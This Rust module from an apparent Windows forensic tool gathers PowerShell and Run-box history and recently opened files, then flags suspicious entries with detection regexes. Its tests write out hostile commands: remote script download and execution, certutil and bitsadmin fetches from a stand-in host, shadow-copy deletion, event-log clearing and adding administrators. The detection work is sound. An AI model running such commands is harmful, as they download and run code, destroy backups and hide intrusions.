//! What people did by hand on the PC: the commands they typed (PowerShell and the Run box) and
//! the files they opened recently (Office, the Recent items of Explorer, jump lists). They
//! complete the programs run and the timeline.
//!
//! The current user's, and with administrator rights the files of every account too. Registry
//! traces are read for the current user only: other accounts' registry hives are only there while
//! they are signed in, and two snapshots must compare the same things.

use std::collections::{BTreeMap, BTreeSet};
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::LazyLock;

use regex::Regex;
use windows_sys::Win32::System::Registry::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};

use crate::model::{Change, ChangeKind, FileEntry, SysItem, UNREADABLE};
use crate::win::{self, RegKey};
use crate::text;

/// The account an item belongs to.
pub const ACCOUNT: &str = "Account";
/// Where a command was typed.
pub const TYPED_IN: &str = "Typed in";
/// The whole command, when the key shortens it.
pub const COMMAND: &str = "Command";
pub const LAST_TYPED: &str = "Last typed";
pub const LAST_OPENED: &str = "Last opened";
pub const FIRST_OPENED: &str = "First opened";
pub const OPENED_WITH: &str = "Opened with";
pub const SEEN_BY: &str = "Seen by";

/// Commands kept per history file, the most recent (PSReadLine remembers 4,096).
const MAX_COMMANDS: usize = 4_096;
/// End of a history file read at most.
const MAX_HISTORY_BYTES: u64 = 8 << 20;
/// Length of a command in a key, and in the Command property.
const MAX_KEY: usize = 300;
const MAX_COMMAND: usize = 8_192;
/// Files opened kept per account, the most recent.
const MAX_OPENED: usize = 5_000;
/// Shortcuts of a Recent folder read, at most (Windows keeps a few hundred)
const MAX_LINKS: usize = 20_000;
/// Jump list files read per account, at most, and the largest one read
const MAX_JUMP_LISTS: usize = 2_000;
const MAX_JUMP_LIST_SIZE: u64 = 32 << 20;

/// Programs some jump lists belong to, by their AppID (the name of the file)
const JUMP_LIST_APPS: &[(&str, &str)] = &[
    ("1b4dd67f29cb1962", "Explorer"),
    ("5f7b5f1e01b83767", "Explorer"),
    ("f01b4d95cf55d32a", "Explorer"),
    ("9b9cdc69c1c24e2b", "Notepad"),
    ("7e4dca80246863e3", "Control Panel"),
    ("12dc1ea8e34b5a6", "Paint"),
];

/// The categories read for the current account only without administrator rights, with the
/// property that names the account of an item.
const PER_ACCOUNT: &[(&str, &str)] =
    &[("bits", "Owner"), ("commands", ACCOUNT), ("opened", ACCOUNT), ("shellbags", ACCOUNT), ("wsl", ACCOUNT), ("crashes", ACCOUNT)];

/// The account this program runs as, named as `policies::account_name` names accounts.
pub fn current_account() -> String {
    super::exec_traces::current_user_sid().and_then(|sid| super::policies::account_name(&sid)).unwrap_or_else(win::user_name)
}

/// The item that says the other accounts could not be read.
pub fn other_accounts_not_read(category: &str, what: &str) -> SysItem {
    let mut it = SysItem::new(category, format!("{} of other accounts {}", what, UNREADABLE));
    it.set("Reason", "administrator rights are needed");
    it.set(ACCOUNT, current_account());
    it
}

fn is_other_accounts_marker(it: &SysItem) -> bool {
    it.key.ends_with(UNREADABLE) && it.key.contains(" of other accounts ")
}

/// When only one of two snapshots read every account (it was taken as administrator), both keep
/// only the items of the account the other one read, so that the rest does not show as added or
/// deleted. Returns the labels of the categories concerned.
pub fn drop_other_accounts(sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Vec<String> {
    let mut v = Vec::new();
    for &(category, prop) in PER_ACCOUNT {
        let marker = |items: &[SysItem]| {
            items.iter().find(|i| i.category == category && is_other_accounts_marker(i)).map(|i| i.get(ACCOUNT).unwrap_or("").to_string())
        };
        let account = match (marker(sa), marker(sb)) {
            (Some(a), None) | (None, Some(a)) => a,
            _ => continue,
        };
        v.push(crate::rules::label(category).to_string());
        for items in [&mut *sa, &mut *sb] {
            items.retain(|i| i.category != category || (!is_other_accounts_marker(i) && i.get(prop).is_none_or(|o| o.eq_ignore_ascii_case(&account))));
        }
    }
    v
}

// =================================================================================================
// Accounts
// =================================================================================================

pub(super) struct Account {
    pub(super) name: String,
    pub(super) profile: PathBuf,
    current: bool,
}

/// The accounts whose files can be read: the current one, and every profile of the PC with
/// administrator rights (Windows' own service accounts too). The second value says whether
/// every account was read.
pub(super) fn accounts() -> (Vec<Account>, bool) {
    let sid = super::exec_traces::current_user_sid().unwrap_or_default();
    let mut v = Vec::new();
    if let Some(p) = std::env::var_os("USERPROFILE") {
        v.push(Account { name: current_account(), profile: PathBuf::from(p), current: true });
    }
    if !win::is_admin() {
        return (v, false);
    }
    let Some(list) = RegKey::open(HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList") else {
        return (v, false);
    };
    for s in list.subkeys() {
        let wanted = s.starts_with("S-1-5-21-") || s.starts_with("S-1-12-1-") || ["S-1-5-18", "S-1-5-19", "S-1-5-20"].contains(&s.as_str());
        if !wanted || s.eq_ignore_ascii_case(&sid) {
            continue;
        }
        let Some((_, data)) = list.open_sub(&s).and_then(|k| k.raw("ProfileImagePath")) else { continue };
        let path = win::expand_env(&win::utf16_bytes(&data));
        if !path.is_empty() {
            v.push(Account { name: super::policies::account_name(&s).unwrap_or(s), profile: PathBuf::from(path), current: false });
        }
    }
    (v, true)
}

/// Other accounts' items start with their name, so that they never mix with the current one's.
fn keyed(account: &Account, s: &str) -> String {
    if account.current {
        s.to_string()
    } else {
        format!("{} > {}", account.name, s)
    }
}

fn modified(p: &Path) -> u64 {
    std::fs::metadata(p)
        .ok()
        .and_then(|m| m.modified().ok())
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map_or(0, |d| d.as_nanos() as u64 / 100 + 116_444_736_000_000_000)
}

fn shorten(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        s.to_string()
    } else {
        format!("{}…", s.chars().take(max).collect::<String>())
    }
}

// =================================================================================================
// Commands typed
// =================================================================================================

#[derive(Default)]
struct Typed {
    command: String,
    places: BTreeSet<String>,
    times: u32,
    last: u64,
}

/// Every command typed in PowerShell (the history PSReadLine keeps, for every host) and in the
/// Run box, one item per account and command.
pub fn commands() -> Vec<SysItem> {
    let (accounts, all) = accounts();
    let mut out = Vec::new();
    for account in &accounts {
        let mut typed: BTreeMap<String, Typed> = BTreeMap::new();
        let mut add = |command: &str, place: &str, last: u64| {
            let t = typed.entry(command.to_lowercase()).or_insert_with(|| Typed { command: command.to_string(), ..Default::default() });
            t.places.insert(place.to_string());
            t.times += 1;
            t.last = t.last.max(last);
        };
        for (host, file) in history_files(&account.profile) {
            let Some(text) = read_end(&file, MAX_HISTORY_BYTES) else { continue };
            let commands = history_commands(&text);
            let last = commands.len().saturating_sub(1);
            let skip = commands.len().saturating_sub(MAX_COMMANDS);
            let written = modified(&file);
            for (i, c) in commands.iter().enumerate().skip(skip) {
                add(c, &host, if i == last { written } else { 0 });
            }
        }
        if account.current {
            for (i, (c, written)) in run_box().into_iter().enumerate() {
                add(&c, "Run box (Win+R)", if i == 0 { written } else { 0 });
            }
        }
        for t in typed.into_values() {
            let shown = t.command.replace('\n', " ⏎ ");
            let mut it = SysItem::new("commands", keyed(account, &shorten(&shown, MAX_KEY)));
            if shown.chars().count() > MAX_KEY || t.command.contains('\n') {
                it.set(COMMAND, shorten(&t.command, MAX_COMMAND));
            }
            it.set(TYPED_IN, t.places.into_iter().collect::<Vec<_>>().join(", "));
            it.set(ACCOUNT, account.name.as_str());
            it.set("Times", t.times.to_string());
            if t.last != 0 {
                it.set(LAST_TYPED, text::filetime(t.last));
            }
            out.push(it);
        }
    }
    if !all {
        out.push(other_accounts_not_read("commands", "Commands"));
    }
    out
}

/// The history files of PSReadLine in a profile, with the program they come from:
/// "ConsoleHost_history.txt" for PowerShell in a console, one file per other host.
fn history_files(profile: &Path) -> Vec<(String, PathBuf)> {
    let dir = profile.join(r"AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine");
    let Ok(rd) = std::fs::read_dir(&dir) else { return Vec::new() };
    let mut v: Vec<(String, PathBuf)> = rd
        .flatten()
        .filter_map(|e| {
            let name = e.file_name().to_string_lossy().into_owned();
            let host = name.strip_suffix("_history.txt")?;
            let host = match host {
                "ConsoleHost" => "PowerShell".to_string(),
                "Visual Studio Code Host" => "PowerShell in Visual Studio Code".to_string(),
                other => format!("PowerShell ({})", other),
            };
            Some((host, e.path()))
        })
        .collect();
    v.sort();
    v
}

/// The end of a text file, from the start of a line.
fn read_end(path: &Path, max: u64) -> Option<String> {
    let mut f = std::fs::File::open(path).ok()?;
    let len = f.metadata().ok()?.len();
    let start = len.saturating_sub(max);
    f.seek(SeekFrom::Start(start)).ok()?;
    let mut buf = Vec::with_capacity((len - start) as usize);
    f.read_to_end(&mut buf).ok()?;
    let text = String::from_utf8_lossy(&buf).into_owned();
    let text = text.strip_prefix('\u{feff}').unwrap_or(&text);
    Some(if start > 0 { text.split_once('\n').map_or("", |(_, rest)| rest).to_string() } else { text.to_string() })
}

/// The commands of a PSReadLine history, oldest first: a command typed on several lines is
/// saved with a backtick at the end of every line but the last.
pub fn history_commands(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current = String::new();
    for line in text.lines() {
        if let Some(head) = line.strip_suffix('`') {
            current.push_str(head);
            current.push('\n');
            continue;
        }
        current.push_str(line);
        let c = current.trim();
        if !c.is_empty() {
            out.push(c.to_string());
        }
        current.clear();
    }
    if !current.trim().is_empty() {
        out.push(current.trim().to_string());
    }
    out
}

/// The commands of the Run box of the current user, most recent first, with the time the most
/// recent was typed.
fn run_box() -> Vec<(String, u64)> {
    let Some(key) = RegKey::open(HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU") else {
        return Vec::new();
    };
    let written = key.info().map_or(0, |i| i.last_write);
    let values: BTreeMap<String, String> = key.values().into_iter().map(|(n, _, d)| (n.to_ascii_lowercase(), win::utf16_bytes(&d))).collect();
    let order = values.get("mrulist").cloned().unwrap_or_default();
    order
        .chars()
        .filter_map(|c| values.get(&c.to_ascii_lowercase().to_string()))
        .map(|v| v.strip_suffix("\\1").unwrap_or(v).trim().to_string())
        .filter(|v| !v.is_empty())
        .map(|v| (v, written))
        .collect()
}

static ENCODED: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)\s[-/]e(c|n|nc|nco|ncod|ncode|ncoded|ncodedc\w*)?\s+[a-z0-9+/]{24,}={0,2}(\s|$)").unwrap());
static DEFENDER_OFF: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)set-mppreference\b.*-disable\w+\s+(\$true|1|true)\b").unwrap());
static SHADOWS_DELETED: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)vssadmin(\.exe)?\s+(delete\s+shadows|resize\s+shadowstorage)|shadowcopy\s+delete|win32_shadowcopy.*(delete|remove-)|wbadmin(\.exe)?\s+delete\s+(catalog|systemstatebackup)").unwrap());
static RECOVERY_OFF: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)bcdedit.*(recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)").unwrap());
static LOG_CLEARED: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)wevtutil(\.exe)?\s+(cl|clear-log)\s|clear-eventlog\b|remove-eventlog\b").unwrap());
static ADMIN_ADDED: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)net1?(\.exe)?\s+localgroup\s+(administrators|administrateurs)\s.*/add|add-localgroupmember\b.*administ").unwrap());
static WINDOWS_TOOL_DOWNLOAD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)certutil(\.exe)?\s.*(-urlcache|-decode)|bitsadmin(\.exe)?\s.*(/transfer|/addfile|/setnotifycmdline)|mshta(\.exe)?\s+[a-z]+:|regsvr32(\.exe)?\s.*/i:https?:|rundll32(\.exe)?\s.*javascript:").unwrap()
});

/// Why a command typed deserves a look: what attackers type once they are on a PC.
pub fn command_concern(command: &str) -> Option<&'static str> {
    if let Some(c) = super::events::script_concern(command) {
        return Some(c);
    }
    let checks: [(&LazyLock<Regex>, &str); 7] = [
        (&ENCODED, "A command ran hidden (encoded) PowerShell code"),
        (&DEFENDER_OFF, "A command turned off a protection of Microsoft Defender"),
        (&SHADOWS_DELETED, "A command deleted the shadow copies or the backups (ransomware does this so that files cannot be restored)"),
        (&RECOVERY_OFF, "A command turned off the recovery of Windows at startup (ransomware does this)"),
        (&LOG_CLEARED, "A command cleared an event log"),
        (&ADMIN_ADDED, "A command added an account to the Administrators group"),
        (&WINDOWS_TOOL_DOWNLOAD, "A command used a Windows tool to download a file or to run code from the internet"),
    ];
    if command.to_ascii_lowercase().contains("add-mppreference") && command.to_ascii_lowercase().contains("-exclusion") {
        return Some("A command added an exclusion to Microsoft Defender");
    }
    checks.iter().find(|(re, _)| re.is_match(command)).map(|(_, why)| *why)
}

// =================================================================================================
// Files opened
// =================================================================================================

/// A file opened, as the traces of an account tell it.
#[derive(Default, Clone)]
struct Opened {
    /// Full path, or a name only
    path: String,
    last: u64,
    first: u64,
    times: u32,
    apps: BTreeSet<String>,
    sources: BTreeSet<&'static str>,
    pinned: bool,
    drive: String,
}

#[derive(Default)]
struct OpenedList {
    by_path: BTreeMap<String, Opened>,
}

impl OpenedList {
    fn add(&mut self, o: Opened) {
        let e = self.by_path.entry(o.path.to_lowercase()).or_insert_with(|| Opened { path: o.path.clone(), ..Default::default() });
        e.last = e.last.max(o.last);
        if o.first != 0 && (e.first == 0 || o.first < e.first) {
            e.first = o.first;
        }
        e.times = e.times.max(o.times);
        e.apps.extend(o.apps);
        e.sources.extend(o.sources);
        e.pinned |= o.pinned;
        if e.drive.is_empty() {
            e.drive = o.drive;
        }
    }

    /// Names known without their folder are added to the files of the same name, when there is
    /// only one.
    fn merge_names(&mut self, names: Vec<Opened>) {
        let mut by_name: BTreeMap<String, Vec<String>> = BTreeMap::new();
        for k in self.by_path.keys() {
            by_name.entry(file_name(k).to_string()).or_default().push(k.clone());
        }
        for o in names {
            match by_name.get(&o.path.to_lowercase()).map(Vec::as_slice) {
                Some([one]) => {
                    let e = self.by_path.get_mut(one).expect("listed");
                    e.sources.extend(o.sources);
                    e.last = e.last.max(o.last);
                }
                _ => self.add(o),
            }
        }
    }
}

fn file_name(p: &str) -> &str {
    p.rsplit(['\\', '/']).next().unwrap_or(p)
}

/// The files opened recently, one item per account and file.
pub fn opened() -> Vec<SysItem> {
    let (accounts, all) = accounts();
    let fixed: Vec<String> = win::fixed_drives().iter().map(|d| d.to_ascii_uppercase()).collect();
    let mut out = Vec::new();
    for account in &accounts {
        let mut list = OpenedList::default();
        if account.current {
            for o in office_files() {
                list.add(o);
            }
        }
        if account.current && !tracks_recent_items() {
            let mut it = SysItem::new("opened", format!("Recent items {}", UNREADABLE));
            it.set("Reason", "Windows keeps none: \"Show recently opened items in Start, Jump Lists and File Explorer\" is turned off");
            out.push(it);
        }
        for o in recent_folder(&account.profile) {
            list.add(o);
        }
        let names = if account.current { recent_docs() } else { Vec::new() };
        list.merge_names(names);
        let mut files: Vec<Opened> = list.by_path.into_values().collect();
        files.sort_by_key(|o| std::cmp::Reverse(o.last));
        files.truncate(MAX_OPENED);
        for o in files {
            out.push(item(account, o, &fixed));
        }
    }
    if !all {
        out.push(other_accounts_not_read("opened", "Files opened"));
    }
    out
}

fn item(account: &Account, o: Opened, fixed: &[String]) -> SysItem {
    let mut it = SysItem::new("opened", keyed(account, &o.path));
    it.set(ACCOUNT, account.name.as_str());
    if o.last != 0 {
        it.set(LAST_OPENED, text::filetime(o.last));
    }
    if o.first != 0 && o.first != o.last {
        it.set(FIRST_OPENED, text::filetime(o.first));
    }
    if o.times > 0 {
        it.set("Times opened", o.times.to_string());
    }
    it.set(OPENED_WITH, o.apps.into_iter().collect::<Vec<_>>().join(", "));
    it.set(SEEN_BY, o.sources.into_iter().collect::<Vec<_>>().join(", "));
    if o.pinned {
        it.set("Pinned", "yes");
    }
    it.set("Drive", o.drive.as_str());
    // Whether it is still there, for files on this PC's own drives (a network path could take long
    // to answer)
    let drive = o.path.get(..3).map(str::to_ascii_uppercase).unwrap_or_default();
    if fixed.contains(&drive) && !Path::new(&o.path).exists() {
        it.set("Still there", "no");
    }
    it
}

/// The files of the Office "Recent" lists of the current user, with the time they were last
/// opened: "[F00000000][T01DB4F3A12345678][O00000000]*C:\path".
fn office_files() -> Vec<Opened> {
    let mut out = Vec::new();
    let Some(office) = RegKey::open(HKEY_CURRENT_USER, r"Software\Microsoft\Office") else { return out };
    for version in office.subkeys().into_iter().filter(|v| v.ends_with(".0")) {
        let Some(v) = office.open_sub(&version) else { continue };
        for app in v.subkeys() {
            let Some(a) = v.open_sub(&app) else { continue };
            let mut lists = Vec::new();
            lists.extend(a.open_sub("File MRU"));
            if let Some(users) = a.open_sub("User MRU") {
                for u in users.subkeys() {
                    lists.extend(users.open_sub(&format!(r"{}\File MRU", u)));
                }
            }
            for list in lists {
                for (name, _, data) in list.values() {
                    if !name.to_ascii_lowercase().starts_with("item ") {
                        continue;
                    }
                    if let Some((path, last)) = office_entry(&win::utf16_bytes(&data)) {
                        let mut o = Opened { path, last, ..Default::default() };
                        o.apps.insert(app.clone());
                        o.sources.insert("Office");
                        out.push(o);
                    }
                }
            }
        }
    }
    out
}

/// The files and folders an account opened, as its Recent folder tells: the shortcuts Windows
/// makes there each time (written when last opened, made when first opened), and the jump lists
/// of the taskbar and Start (when last opened, how many times, pinned).
fn recent_folder(profile: &Path) -> Vec<Opened> {
    use std::os::windows::fs::MetadataExt;
    let recent = profile.join(r"AppData\Roaming\Microsoft\Windows\Recent");
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(&recent) {
        for e in rd.flatten().take(MAX_LINKS) {
            let p = e.path();
            if !p.extension().is_some_and(|x| x.eq_ignore_ascii_case("lnk")) {
                continue;
            }
            let Ok(meta) = e.metadata() else { continue };
            if meta.len() > 1 << 20 {
                continue;
            }
            let Some((link, _)) = std::fs::read(&p).ok().and_then(|d| super::shelllink::parse(&d)) else { continue };
            if link.target.is_empty() {
                continue;
            }
            let mut o = Opened {
                path: link.target.clone(),
                last: meta.last_write_time(),
                first: meta.creation_time(),
                drive: drive_text(&link),
                ..Default::default()
            };
            o.sources.insert("Recent items");
            out.push(o);
        }
    }
    for (folder, automatic) in [("AutomaticDestinations", true), ("CustomDestinations", false)] {
        let Ok(rd) = std::fs::read_dir(recent.join(folder)) else { continue };
        for e in rd.flatten().take(MAX_JUMP_LISTS) {
            let p = e.path();
            if e.metadata().map_or(true, |m| m.len() > MAX_JUMP_LIST_SIZE) {
                continue;
            }
            let Ok(data) = std::fs::read(&p) else { continue };
            let id = p.file_name().map(|n| n.to_string_lossy().to_ascii_lowercase()).unwrap_or_default();
            let id = id.split('.').next().unwrap_or("");
            let app = JUMP_LIST_APPS.iter().find(|(a, _)| *a == id).map(|(_, name)| *name);
            let entries = if automatic { super::jumplist::parse_automatic(&data).unwrap_or_default() } else { super::jumplist::parse_custom(&data) };
            for j in entries {
                // Quick access pins are listed as "knownfolder:{GUID}": their shortcut has the folder
                let path = if j.path.is_empty() || j.path.starts_with("knownfolder:") {
                    j.link.as_ref().map(|l| l.target.clone()).unwrap_or_default()
                } else {
                    j.path.clone()
                };
                if path.is_empty() || path.starts_with("knownfolder:") {
                    continue;
                }
                // The tasks a program puts in its jump list run the program itself: not files opened
                if !automatic && is_program(&path) {
                    continue;
                }
                let mut o = Opened {
                    path,
                    last: j.last_opened,
                    times: j.count,
                    pinned: j.pinned,
                    drive: j.link.as_ref().map(drive_text).unwrap_or_default(),
                    ..Default::default()
                };
                o.apps.extend(app.map(String::from));
                o.sources.insert("Jump list");
                out.push(o);
            }
        }
    }
    out
}

fn is_program(path: &str) -> bool {
    let l = path.to_ascii_lowercase();
    [".exe", ".com", ".msc"].iter().any(|x| l.ends_with(x))
}

/// The drive a shortcut's target was on, when it is not one of the PC's own: a USB key, a
/// network share, a disc.
fn drive_text(l: &super::shelllink::ShellLink) -> String {
    let kind = match l.drive_type {
        2 => "Removable drive",
        4 => "Network drive",
        5 => "CD or DVD",
        _ if l.target.starts_with(r"\\") => "Network share",
        _ => return String::new(),
    };
    let mut s = kind.to_string();
    if !l.volume_label.is_empty() {
        s.push_str(&format!(" \"{}\"", l.volume_label));
    }
    if l.drive_serial != 0 && l.drive_type != 4 {
        s.push_str(&format!(" (serial {:04X}-{:04X})", l.drive_serial >> 16, l.drive_serial & 0xFFFF));
    }
    s
}

/// Whether Windows keeps the recent items of the current user (Settings > Personalization >
/// Start, or the NoRecentDocsHistory policy).
fn tracks_recent_items() -> bool {
    let dword = |key: &str, name: &str| {
        RegKey::open(HKEY_CURRENT_USER, key).and_then(|k| k.raw(name)).and_then(|(_, d)| d.get(..4).map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]])))
    };
    dword(r"Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced", "Start_TrackDocs") != Some(0)
        && dword(r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoRecentDocsHistory").unwrap_or(0) == 0
}

/// The path and the time of an Office "File MRU" value.
pub fn office_entry(v: &str) -> Option<(String, u64)> {
    let (head, path) = v.split_once('*')?;
    let time = head.split('[').find_map(|p| p.strip_prefix('T')).and_then(|t| u64::from_str_radix(t.trim_end_matches(']'), 16).ok()).unwrap_or(0);
    let path = path.trim();
    (!path.is_empty()).then(|| (path.to_string(), time))
}

/// The names of the "Recent documents" of Explorer (the registry keeps their names, not their
/// folders), with the time of the most recent of each list.
fn recent_docs() -> Vec<Opened> {
    let mut out = Vec::new();
    let Some(root) = RegKey::open(HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs") else { return out };
    let mut lists = vec![root.subkeys().into_iter().filter_map(|s| root.open_sub(&s)).collect::<Vec<_>>()];
    lists[0].insert(0, root);
    for key in lists.into_iter().flatten() {
        let written = key.info().map_or(0, |i| i.last_write);
        let values: BTreeMap<String, Vec<u8>> = key.values().into_iter().map(|(n, _, d)| (n.to_ascii_lowercase(), d)).collect();
        let order: Vec<u32> = values.get("mrulistex").map(|d| d.as_chunks::<4>().0.iter().map(|c| u32::from_le_bytes(*c)).take_while(|i| *i != u32::MAX).collect()).unwrap_or_default();
        for (pos, index) in order.iter().enumerate() {
            let Some(data) = values.get(&index.to_string()) else { continue };
            let name = recent_doc_name(data);
            if name.is_empty() {
                continue;
            }
            let mut o = Opened { path: name, last: if pos == 0 { written } else { 0 }, ..Default::default() };
            o.sources.insert("Recent documents");
            out.push(o);
        }
    }
    out
}

/// The name a RecentDocs value starts with (UTF-16, up to a NUL).
fn recent_doc_name(data: &[u8]) -> String {
    let w: Vec<u16> = data.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).take_while(|c| *c != 0).collect();
    String::from_utf16_lossy(&w).trim().to_string()
}

/// File types attackers send to get code run: scripts and HTML applications, and disk images
/// that hide them from the "downloaded from the internet" mark.
const DELIVERY_TYPES: &[&str] = &[
    "hta", "vbs", "vbe", "jse", "wsf", "wsh", "iso", "img", "vhd", "vhdx", "one", "xll", "iqy", "slk", "appref-ms", "library-ms", "settingcontent-ms", "scr", "cpl",
];

/// Why a file opened deserves a look.
pub fn opened_concerns(it: &SysItem) -> Vec<String> {
    if it.key.ends_with(UNREADABLE) {
        return Vec::new();
    }
    let path = it.key.rsplit(" > ").next().unwrap_or(&it.key);
    let name = file_name(path);
    let mut v = Vec::new();
    let ext = name.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).unwrap_or_default();
    if DELIVERY_TYPES.contains(&ext.as_str()) {
        v.push(format!("A .{} file was opened: a type of file often sent to get a program run", ext));
    }
    let f = FileEntry { name: name.to_string(), ..Default::default() };
    let dir = crate::model::path_parent(path);
    v.extend(crate::suspicious::concerns(dir, &f).into_iter().filter(|c| c.strong).map(|c| c.text));
    v
}

/// Why a command or a file opened deserves a look, for the check of a snapshot.
pub fn reasons(it: &SysItem) -> Vec<String> {
    match it.category.as_str() {
        "commands" if !it.key.ends_with(UNREADABLE) => {
            command_concern(it.get(COMMAND).unwrap_or(&it.key)).map(|r| vec![r.to_string()]).unwrap_or_default()
        }
        "opened" => opened_concerns(it),
        _ => Vec::new(),
    }
}

/// In a comparison: a command typed or a file opened for the first time is shown, and can deserve
/// a look. One typed or opened again is noise, and traces that are gone have aged out.
pub fn classify(c: &mut Change) {
    if c.kind != ChangeKind::Added {
        c.noise = true;
        return;
    }
    c.noise = false;
    for r in c.new_item.as_ref().map(reasons).unwrap_or_default() {
        c.add_reason(&r);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commands_of_a_history() {
        let h = "\u{feff}Get-Process\r\n\r\n$a = 1`\r\n$b = 2\r\ndir\r\n";
        assert_eq!(history_commands(h.strip_prefix('\u{feff}').unwrap()), vec!["Get-Process", "$a = 1\n$b = 2", "dir"]);
        assert_eq!(history_commands("unfinished`"), vec!["unfinished"]);
    }

    #[test]
    fn commands_that_deserve_a_look() {
        let yes = [
            "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')",
            "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=",
            "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "Add-MpPreference -ExclusionPath C:\\Users\\Public",
            "vssadmin delete shadows /all /quiet",
            "wmic shadowcopy delete",
            "bcdedit /set {default} recoveryenabled No",
            "wevtutil cl Security",
            "Clear-EventLog -LogName System",
            "net localgroup administrators bob /add",
            "certutil -urlcache -split -f http://x/a.exe a.exe",
            "bitsadmin /transfer job http://x/a.exe C:\\a.exe",
            "mshta http://x/a.hta",
        ];
        for c in yes {
            assert!(command_concern(c).is_some(), "{c}");
        }
        let no = [
            "Get-Process",
            "Set-MpPreference -DisableRealtimeMonitoring $false",
            "git commit -m \"fix\"",
            "cargo build --release",
            "notepad C:\\temp\\enc.txt",
            "wevtutil qe System /c:5",
            "vssadmin list shadows",
            "certutil -hashfile a.exe SHA256",
            "Get-Content .\\log.txt -Encoding UTF8",
        ];
        for c in no {
            assert_eq!(command_concern(c), None, "{c}");
        }
    }

    #[test]
    fn office_values() {
        assert_eq!(
            office_entry(r"[F00000000][T01DB4F3A12345678][O00000000]*C:\Users\Bob\Documents\Budget.xlsx"),
            Some((r"C:\Users\Bob\Documents\Budget.xlsx".to_string(), 0x01DB4F3A12345678))
        );
        assert_eq!(office_entry(r"[F00000000][T01CB0000AAAAAAAA]*\\server\share\a.docx").map(|e| e.1), Some(0x01CB0000AAAAAAAA));
        assert_eq!(office_entry("no star"), None);
    }

    #[test]
    fn names_join_the_files_they_name() {
        let mut list = OpenedList::default();
        list.add(Opened { path: r"C:\Docs\Report.docx".into(), last: 5, sources: ["Office"].into(), ..Default::default() });
        list.add(Opened { path: r"C:\A\same.txt".into(), ..Default::default() });
        list.add(Opened { path: r"C:\B\same.txt".into(), ..Default::default() });
        list.merge_names(vec![
            Opened { path: "report.docx".into(), last: 9, sources: ["Recent documents"].into(), ..Default::default() },
            Opened { path: "same.txt".into(), sources: ["Recent documents"].into(), ..Default::default() },
            Opened { path: "other.pdf".into(), sources: ["Recent documents"].into(), ..Default::default() },
        ]);
        let r = &list.by_path[r"c:\docs\report.docx"];
        assert_eq!((r.last, r.sources.len()), (9, 2));
        // Two files of that name: the name stays on its own
        assert!(list.by_path.contains_key("same.txt") && list.by_path.contains_key("other.pdf"));
    }

    #[test]
    fn files_opened_that_deserve_a_look() {
        let it = |k: &str| SysItem::new("opened", k);
        assert!(opened_concerns(&it(r"C:\Users\Bob\Downloads\invoice.hta"))[0].contains(".hta"));
        assert!(opened_concerns(&it(r"bob > C:\Users\Bob\Downloads\Scan.iso"))[0].contains(".iso"));
        assert!(!opened_concerns(&it(r"C:\Users\Bob\Downloads\invoice.pdf.exe")).is_empty());
        assert!(opened_concerns(&it(r"C:\Users\Bob\Documents\Budget.xlsx")).is_empty());
    }

    #[test]
    fn other_accounts_are_compared_only_when_both_read_them() {
        let item = |cat: &str, key: &str, account: &str| {
            let mut it = SysItem::new(cat, key);
            it.set(ACCOUNT, account);
            it
        };
        let mut marker = other_accounts_not_read("commands", "Commands");
        marker.set(ACCOUNT, "bob");
        let mut admin = vec![item("commands", "dir", "bob"), item("commands", "alice > whoami", "alice"), item("opened", r"alice > C:\a.txt", "alice")];
        let mut user = vec![item("commands", "dir", "bob"), marker];
        assert_eq!(drop_other_accounts(&mut admin, &mut user), vec!["Commands typed"]);
        assert_eq!(admin.iter().map(|i| i.key.as_str()).collect::<Vec<_>>(), vec!["dir", r"alice > C:\a.txt"]);
        assert_eq!(user.iter().map(|i| i.key.as_str()).collect::<Vec<_>>(), vec!["dir"]);
    }

    #[test]
    #[ignore]
    fn traces_of_this_pc() {
        let t = std::time::Instant::now();
        let c = commands();
        let o = opened();
        println!("{} commands and {} files opened in {:.2?}", c.len(), o.len(), t.elapsed());
        let count = |v: &[SysItem], p: &str, s: &str| v.iter().filter(|i| i.get(p).is_some_and(|x| x.contains(s))).count();
        println!(
            "commands: PowerShell {}, Run box {}, with a concern {}, unread markers {}",
            count(&c, TYPED_IN, "PowerShell"),
            count(&c, TYPED_IN, "Run box"),
            c.iter().filter(|i| !reasons(i).is_empty()).count(),
            c.iter().filter(|i| i.key.ends_with(UNREADABLE)).count()
        );
        println!(
            "opened: Office {}, Recent documents {}, Recent items {}, Jump list {} (pinned {}, with a time {}, opened with a known program {}), on another drive {}, names only {}, still there no {}, with a concern {}",
            count(&o, SEEN_BY, "Office"),
            count(&o, SEEN_BY, "Recent documents"),
            count(&o, SEEN_BY, "Recent items"),
            count(&o, SEEN_BY, "Jump list"),
